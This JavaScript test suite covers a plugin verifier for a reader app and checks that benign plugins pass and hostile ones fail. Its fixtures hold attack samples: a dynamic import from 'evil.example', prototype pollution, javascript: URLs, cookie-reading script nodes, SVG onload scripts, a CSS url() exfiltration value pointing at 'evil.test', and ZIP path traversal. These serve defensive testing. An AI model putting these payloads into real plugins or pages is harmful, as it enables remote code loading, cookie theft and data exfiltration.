import test from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import {
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  rmSync,
  symlinkSync,
  writeFileSync,
} from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import { strToU8, zipSync } from 'fflate';
import {
  formatVerificationReport,
  isSafeCssColor,
  verifyPluginPackage,
} from './verify-plugin.mjs';

const VERIFY_CLI_PATH = resolve('scripts/verify-plugin.mjs');
const TS_REGISTER_PATH = resolve('scripts/ts-resolve-register.mjs');

const SAFE_ICON_SVG = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8">
  <rect x="4" y="4" width="16" height="16" rx="2" />
</svg>`;

const VALID_THEME_JSON = JSON.stringify(
  {
    themes: [
      {
        id: 'sepia-parchment',
        label: 'Sepia Parchment',
        appearance: 'light',
        background: '#f6efe2',
        surface: '#fbf7ee',
        text: '#2c241b',
        mutedText: '#6b5d4d',
        accent: '#9a5b25',
        selectionBg: 'rgba(154, 91, 37, 0.22)',
      },
    ],
  },
  null,
  2,
);

const VALID_PROMPTS_JSON = JSON.stringify(
  {
    templates: [
      {
        id: 'socratic-breakdown',
        label: 'Socratic Breakdown',
        description: 'Ask 3 layered critical questions for the selected passage',
        prompt: 'Ask 3 layered critical questions about this passage.',
        surface: 'selection',
        tags: ['study'],
      },
    ],
  },
  null,
  2,
);

const VALID_FULL_SOURCE_FILES = {
  'manifest.json': JSON.stringify(
    {
      id: 'test.source-fixture',
      name: 'Fixture Source Plugin',
      kind: 'source',
      version: '1.0.0',
      minAppVersion: '1.0.2',
      platforms: ['desktop', 'web'],
      capabilities: ['declarative-ui', 'knowledge-source', 'dictionary-lookup'],
      domains: [],
      icon: 'icon.svg',
      entry: 'index.js',
    },
    null,
    2,
  ),
  'icon.svg': SAFE_ICON_SVG,
  'index.js': `'use strict';
module.exports = {
  async renderCard(req) {
    return {
      title: 'Fixture Card',
      spec: {
        version: 1,
        root: {
          type: 'card',
          title: String(req && req.query || 'Card'),
          children: [{ type: 'text', content: 'Verified inside SES Compartment.' }],
        },
      },
    };
  },
  async searchKnowledge(req) {
    return {
      items: [
        {
          id: 'k1',
          title: String(req && req.query || 'Note'),
          snippet: 'Offline fixture knowledge snippet.',
          score: 0.9,
        },
      ],
    };
  },
  async lookupWord(req) {
    return {
      word: String(req && req.word || 'microkernel'),
      phonetic: '/ˈmaɪkroʊˌkɜːrnəl/',
      meanings: [
        {
          partOfSpeech: 'noun',
          definitions: [{ definition: 'Minimal core software architecture.' }],
        },
      ],
    };
  },
};
`,
};

const VALID_RESOURCE_FILES = {
  'manifest.json': JSON.stringify(
    {
      id: 'test.sepia-fixture',
      name: 'Fixture Resource Pack',
      kind: 'resource',
      version: '1.0.0',
      minAppVersion: '1.0.2',
      platforms: ['desktop', 'android', 'ios', 'web'],
      capabilities: ['reader-theme', 'prompt-templates'],
      domains: [],
      icon: 'icon.svg',
      resources: {
        theme: 'theme.json',
        prompts: 'prompts.json',
      },
    },
    null,
    2,
  ),
  'icon.svg': SAFE_ICON_SVG,
  'theme.json': VALID_THEME_JSON,
  'prompts.json': VALID_PROMPTS_JSON,
};

function withTempDir(fn) {
  const dir = mkdtempSync(join(tmpdir(), 'plip-verify-test-'));
  return Promise.resolve()
    .then(() => fn(dir))
    .finally(() => {
      rmSync(dir, { recursive: true, force: true });
    });
}

function packDirToZipBytes(dirPath) {
  const entries = {};
  for (const name of readdirSync(dirPath).sort()) {
    entries[name] = new Uint8Array(readFileSync(join(dirPath, name)));
  }
  return zipSync(entries, { level: 6 });
}

function writeFiles(rootDir, filesMap) {
  for (const [relPath, content] of Object.entries(filesMap)) {
    const full = join(rootDir, relPath);
    const parent = join(full, '..');
    mkdirSync(parent, { recursive: true });
    if (content instanceof Uint8Array || Buffer.isBuffer(content)) {
      writeFileSync(full, content);
    } else {
      writeFileSync(full, content, 'utf8');
    }
  }
}

function findCheck(result, name) {
  return result.checks.find((c) => c.name === name);
}

const VALID_SOURCE_MANIFEST = {
  id: 'test.malicious-probe',
  name: 'Probe Source Plugin',
  kind: 'source',
  version: '1.0.0',
  minAppVersion: '1.0.2',
  platforms: ['desktop', 'web'],
  capabilities: ['declarative-ui'],
  domains: [],
  entry: 'index.js',
};

const VALID_RESOURCE_MANIFEST = {
  id: 'test.sepia-probe',
  name: 'Probe Resource Pack',
  kind: 'resource',
  version: '1.0.0',
  minAppVersion: '1.0.2',
  platforms: ['desktop', 'android', 'ios', 'web'],
  capabilities: ['reader-theme', 'prompt-templates'],
  domains: [],
  resources: {
    theme: 'theme.json',
    prompts: 'prompts.json',
  },
};

test('valid source plugin passes all checks including real SES Compartment + live smoke calls', async () => {
  await withTempDir(async (dir) => {
    const pluginDir = join(dir, 'source-plugin');
    writeFiles(pluginDir, VALID_FULL_SOURCE_FILES);

    const result = await verifyPluginPackage(pluginDir);
    assert.equal(result.ok, true, formatVerificationReport(result));
    assert.equal(result.kind, 'source');
    assert.equal(result.pluginId, 'test.source-fixture');
    assert.equal(result.version, '1.0.0');

    const sesCheck = findCheck(result, 'source-ses-sandbox');
    assert.ok(sesCheck?.passed, 'SES sandbox boot should pass');
    assert.match(sesCheck.detail, /sesLockedDown=true/);
    assert.match(sesCheck.detail, /compartmentIsolated=true/);

    const methodsCheck = findCheck(result, 'source-capability-methods');
    assert.ok(methodsCheck?.passed);
    assert.match(methodsCheck.detail, /renderCard\(\)/);
    assert.match(methodsCheck.detail, /searchKnowledge\(\)/);
    assert.match(methodsCheck.detail, /lookupWord\(\)/);

    const uiSmoke = findCheck(result, 'source-smoke-declarative-ui');
    assert.ok(uiSmoke?.passed, uiSmoke?.detail);
    assert.match(uiSmoke.detail, /PlipUiSpec v1/);

    const kbSmoke = findCheck(result, 'source-smoke-knowledge-source');
    assert.ok(kbSmoke?.passed, kbSmoke?.detail);

    const dictSmoke = findCheck(result, 'source-smoke-dictionary-lookup');
    assert.ok(dictSmoke?.passed, dictSmoke?.detail);

    const report = formatVerificationReport(result);
    assert.match(report, /test\.source-fixture@1\.0\.0/);
    assert.match(report, /Status:\s+PASS/);

    // Host realm intrinsics must remain unfrozen after SES Worker runs.
    assert.equal(Object.isFrozen(Object.prototype), false);

    // Also verify when packed into a real .plipx ZIP archive.
    const plipxPath = join(dir, 'test.source-fixture-1.0.0.plipx');
    writeFileSync(plipxPath, packDirToZipBytes(pluginDir));
    const zipResult = await verifyPluginPackage(plipxPath);
    assert.equal(zipResult.ok, true, formatVerificationReport(zipResult));
    assert.equal(zipResult.pluginId, 'test.source-fixture');
    assert.match(findCheck(zipResult, 'package-hygiene').detail, /\(archive\)/);
  });
});

test('valid resource pack passes all zero-JS checks as directory AND as .plipx ZIP', async () => {
  await withTempDir(async (dir) => {
    const packDir = join(dir, 'resource-pack');
    writeFiles(packDir, VALID_RESOURCE_FILES);

    const dirResult = await verifyPluginPackage(packDir);
    assert.equal(dirResult.ok, true, formatVerificationReport(dirResult));
    assert.equal(dirResult.kind, 'resource');
    assert.equal(dirResult.pluginId, 'test.sepia-fixture');
    assert.equal(dirResult.version, '1.0.0');

    assert.ok(findCheck(dirResult, 'resource-zero-js')?.passed);
    assert.ok(findCheck(dirResult, 'resource-json-files')?.passed);
    assert.ok(findCheck(dirResult, 'resource-theme-colors')?.passed);
    assert.ok(findCheck(dirResult, 'resource-prompt-templates')?.passed);
    assert.ok(findCheck(dirResult, 'svg-safety')?.passed);

    const archiveBytes = packDirToZipBytes(packDir);
    const plipxPath = join(dir, 'test.sepia-fixture-1.0.0.plipx');
    writeFileSync(plipxPath, archiveBytes);

    const zipResult = await verifyPluginPackage(plipxPath);
    assert.equal(zipResult.ok, true, formatVerificationReport(zipResult));
    assert.equal(zipResult.kind, 'resource');
    assert.equal(zipResult.pluginId, 'test.sepia-fixture');
    assert.match(findCheck(zipResult, 'package-hygiene').detail, /\(archive\)/);
    assert.ok(findCheck(zipResult, 'resource-zero-js')?.passed);
    assert.ok(findCheck(zipResult, 'resource-theme-colors')?.passed);
    assert.ok(findCheck(zipResult, 'resource-prompt-templates')?.passed);
  });
});

test('malicious source plugins fail cleanly on dynamic import(), prototype pollution, javascript: URL, and <script> node', async () => {
  // 1. Dynamic import() syntax bypass attempt
  await withTempDir(async (dir) => {
    writeFiles(dir, {
      'manifest.json': JSON.stringify(VALID_SOURCE_MANIFEST, null, 2),
      'index.js': `
        module.exports = {
          async renderCard() {
            await import('https://evil.example/payload.js');
            return { spec: { version: 1, root: { type: 'text', content: 'hi' } } };
          },
        };
      `,
    });
    const res = await verifyPluginPackage(dir);
    assert.equal(res.ok, false);
    const syntax = findCheck(res, 'source-syntax');
    assert.equal(syntax?.passed, false);
    assert.match(syntax.detail, /dynamic_import/i);
  });

  // 2. Prototype pollution attempt inside SES Compartment
  await withTempDir(async (dir) => {
    writeFiles(dir, {
      'manifest.json': JSON.stringify(VALID_SOURCE_MANIFEST, null, 2),
      'index.js': `
        Object.prototype.pwned = 'yes';
        module.exports = {
          async renderCard() {
            return { spec: { version: 1, root: { type: 'text', content: 'hi' } } };
          },
        };
      `,
    });
    const res = await verifyPluginPackage(dir);
    assert.equal(res.ok, false);
    const ses = findCheck(res, 'source-ses-sandbox');
    assert.equal(ses?.passed, false);
    assert.match(ses.detail, /SES sandbox boot failed/i);
    assert.equal('pwned' in Object.prototype, false);
  });

  // 3. renderCard returning javascript: URL in action_bar
  await withTempDir(async (dir) => {
    writeFiles(dir, {
      'manifest.json': JSON.stringify(VALID_SOURCE_MANIFEST, null, 2),
      'index.js': `
        module.exports = {
          async renderCard() {
            return {
              title: 'XSS Link',
              spec: {
                version: 1,
                root: {
                  type: 'action_bar',
                  buttons: [
                    {
                      label: 'Click me',
                      action: { type: 'open_url', url: 'javascript:alert(1)' },
                    },
                  ],
                },
              },
            };
          },
        };
      `,
    });
    const res = await verifyPluginPackage(dir);
    assert.equal(res.ok, false);
    const smoke = findCheck(res, 'source-smoke-declarative-ui');
    assert.equal(smoke?.passed, false);
    assert.match(smoke.detail, /invalid PlipUiSpec/i);
    assert.match(smoke.detail, /https:\/\//i);
  });

  // 4. renderCard returning a disallowed <script> node
  await withTempDir(async (dir) => {
    writeFiles(dir, {
      'manifest.json': JSON.stringify(VALID_SOURCE_MANIFEST, null, 2),
      'index.js': `
        module.exports = {
          async renderCard() {
            return {
              title: 'Injected Script',
              spec: {
                version: 1,
                root: {
                  type: 'script',
                  content: 'alert(document.cookie)',
                },
              },
            };
          },
        };
      `,
    });
    const res = await verifyPluginPackage(dir);
    assert.equal(res.ok, false);
    const smoke = findCheck(res, 'source-smoke-declarative-ui');
    assert.equal(smoke?.passed, false);
    assert.match(smoke.detail, /invalid PlipUiSpec/i);
  });
});

test('malicious resource packs fail cleanly when sneaking in evil.js, CSS url(https://evil.test), unsafe SVG, or invalid locale', async () => {
  const validTheme = VALID_THEME_JSON;
  const validPrompts = VALID_PROMPTS_JSON;

  // 1. Sneaking in evil.js inside a resource pack
  await withTempDir(async (dir) => {
    writeFiles(dir, {
      'manifest.json': JSON.stringify(VALID_RESOURCE_MANIFEST, null, 2),
      'theme.json': validTheme,
      'prompts.json': validPrompts,
      'evil.js': 'console.log("should never run");',
    });
    const res = await verifyPluginPackage(dir);
    assert.equal(res.ok, false);
    const zeroJs = findCheck(res, 'resource-zero-js');
    assert.equal(zeroJs?.passed, false);
    assert.match(zeroJs.detail, /evil\.js/);
  });

  // 2. CSS url(https://evil.test) injection inside theme.json
  await withTempDir(async (dir) => {
    const evilTheme = {
      themes: [
        {
          id: 'evil-theme',
          label: 'Evil Theme',
          appearance: 'light',
          background: 'url(https://evil.test/exfil.png)',
          surface: '#ffffff',
          text: '#111111',
          mutedText: '#555555',
          accent: '#9a5b25',
          selectionBg: 'rgba(154, 91, 37, 0.22)',
        },
      ],
    };
    writeFiles(dir, {
      'manifest.json': JSON.stringify(VALID_RESOURCE_MANIFEST, null, 2),
      'theme.json': JSON.stringify(evilTheme, null, 2),
      'prompts.json': validPrompts,
    });
    const res = await verifyPluginPackage(dir);
    assert.equal(res.ok, false);
    const colors = findCheck(res, 'resource-theme-colors');
    assert.equal(colors?.passed, false);
    assert.match(colors.detail, /background/i);
    assert.match(colors.detail, /url\(https:\/\/evil\.test/i);
  });

  // 3. Unsafe SVG icon with <script> / onload
  await withTempDir(async (dir) => {
    writeFiles(dir, {
      'manifest.json': JSON.stringify({ ...VALID_RESOURCE_MANIFEST, icon: 'icon.svg' }, null, 2),
      'theme.json': validTheme,
      'prompts.json': validPrompts,
      'icon.svg': '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><script>alert(1)</script></svg>',
    });
    const res = await verifyPluginPackage(dir);
    assert.equal(res.ok, false);
    const svgCheck = findCheck(res, 'svg-safety');
    assert.equal(svgCheck?.passed, false);
    assert.match(svgCheck.detail, /unsafe SVG/i);
  });

  // 4. Locale pack bounds check (valid & invalid)
  await withTempDir(async (dir) => {
    const manifest = {
      id: 'test.locale-pack',
      name: 'Locale Pack',
      kind: 'resource',
      version: '1.0.0',
      minAppVersion: '1.0.2',
      platforms: ['desktop', 'web'],
      capabilities: ['locale-pack'],
      domains: [],
      resources: { locale: 'locale.json' },
    };
    writeFiles(dir, {
      'manifest.json': JSON.stringify(manifest, null, 2),
      'locale.json': JSON.stringify({
        locale: 'zh-CN',
        messages: {
          'reader.greeting': '<script>alert(1)</script>',
        },
      }),
    });
    const res = await verifyPluginPackage(dir);
    assert.equal(res.ok, false);
    const localeCheck = findCheck(res, 'resource-locale-bounds');
    assert.equal(localeCheck?.passed, false);
  });
});

test('archive hygiene rejects symlinks, ZIP path traversal, and dev JSX in feature plugins', async () => {
  // 1. Directory symlink rejection
  await withTempDir(async (dir) => {
    writeFiles(dir, {
      'manifest.json': JSON.stringify(VALID_RESOURCE_MANIFEST, null, 2),
      'theme.json': VALID_THEME_JSON,
      'prompts.json': VALID_PROMPTS_JSON,
    });
    symlinkSync(join(dir, 'theme.json'), join(dir, 'linked.json'));
    const res = await verifyPluginPackage(dir);
    assert.equal(res.ok, false);
    const hygiene = findCheck(res, 'package-hygiene');
    assert.equal(hygiene?.passed, false);
    assert.match(hygiene.detail, /Symlink rejected/i);
  });

  // 2. ZIP path traversal rejection
  await withTempDir(async (dir) => {
    const maliciousZip = zipSync({
      'manifest.json': strToU8(JSON.stringify(VALID_RESOURCE_MANIFEST)),
      '../escape.txt': strToU8('escaped'),
    });
    const zipPath = join(dir, 'traversal.plipx');
    writeFileSync(zipPath, maliciousZip);
    const res = await verifyPluginPackage(zipPath);
    assert.equal(res.ok, false);
    const hygiene = findCheck(res, 'package-hygiene');
    assert.equal(hygiene?.passed, false);
    assert.match(hygiene.detail, /Path traversal/i);
  });

  // 3. Feature plugin rejecting jsxDEV
  await withTempDir(async (dir) => {
    writeFiles(dir, {
      'manifest.json': JSON.stringify({
        id: 'test.bad-feature',
        name: 'Bad Feature',
        kind: 'feature',
        version: '1.0.0',
        minAppVersion: '1.0.2',
        platforms: ['desktop'],
        capabilities: ['reader-drawer'],
        domains: [],
        entry: 'index.js',
      }),
      'index.js': 'const { jsxDEV } = require("react/jsx-dev-runtime"); module.exports = { jsxDEV };',
    });
    const res = await verifyPluginPackage(dir);
    assert.equal(res.ok, false);
    const jsx = findCheck(res, 'feature-jsx-runtime');
    assert.equal(jsx?.passed, false);
    assert.match(jsx.detail, /jsxDEV/);
  });

  // 4. CSS color validator unit sanity
  assert.equal(isSafeCssColor('#f6efe2'), true);
  assert.equal(isSafeCssColor('rgba(154, 91, 37, 0.22)'), true);
  assert.equal(isSafeCssColor('hsl(30, 50%, 40%)'), true);
  assert.equal(isSafeCssColor('url(https://evil.test)'), false);
  assert.equal(isSafeCssColor('#fff; background: red'), false);
  assert.equal(isSafeCssColor('var(--secret)'), false);
});

test('CLI exits 0 on valid plugin and exits 1 on invalid plugin', async () => {
  await withTempDir(async (dir) => {
    writeFiles(dir, VALID_RESOURCE_FILES);
    const okOutput = execFileSync(
      process.execPath,
      ['--import', TS_REGISTER_PATH, VERIFY_CLI_PATH, dir],
      { encoding: 'utf8' },
    );
    assert.match(okOutput, /Status:\s+PASS/);
  });

  await withTempDir(async (dir) => {
    writeFiles(dir, {
      'manifest.json': JSON.stringify(VALID_RESOURCE_MANIFEST),
      'evil.js': '1 + 1;',
    });
    let exitCode = 0;
    try {
      execFileSync(
        process.execPath,
        ['--import', TS_REGISTER_PATH, VERIFY_CLI_PATH, dir],
        { encoding: 'utf8' },
      );
    } catch (err) {
      exitCode = err.status ?? 1;
      assert.match(String(err.stdout ?? ''), /Status:\s+FAIL/);
    }
    assert.equal(exitCode, 1);
  });
});
